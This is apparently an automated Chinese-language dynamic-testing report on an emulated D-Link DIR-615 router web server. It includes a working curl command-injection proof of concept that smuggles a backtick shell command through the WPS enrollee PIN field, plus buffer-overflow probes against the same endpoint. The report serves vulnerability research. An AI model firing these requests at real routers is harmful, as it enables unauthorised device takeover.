# 动态验证（待人工复核）

- 目标：`/home/vboxuser/dir615r-work/rootfs/sbin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 2 · `sub_411B48` → system[ci]

- 结论：**动态崩溃**
- 源：get_cgi(wps_sta_enrollee_pin) · via `v9` · 端点 `/set_sta_enrollee_pin.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `wps_sta_enrollee_pin` = `html_response_…（176B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/set_sta_enrollee_pin.cgi" -H "Content-Type: application/x-www-form-urlencoded" -H "Host: 192.168.0.1:80" -H "Connection: close" --data "wps_sta_enrollee_pin=html_response_page%3Ddo_wps.asp%26html_response_return_page%3Ddo_wps.asp%26wps_pin_radio%3D1%26btn_connect%3DConnect%26wps_sta_enrollee_pin%3D%2560%252Fbin%252Fecho%2BPWNED%253E%252Ftmp%252Fd615_wps_marker%2560"
```

## 链 0 · `sub_411B48` → sprintf[bof]

- 结论：**未打出崩溃**
- 源：get_cgi(wps_sta_enrollee_pin) · via `enrollee` · 端点 `/set_sta_enrollee_pin.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `wps_sta_enrollee_pin` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `wps_sta_enrollee_pin` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `wps_sta_enrollee_pin` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `wps_sta_enrollee_pin` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `wps_sta_enrollee_pin` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/set_sta_enrollee_pin.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "wps_sta_enrollee_pin=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

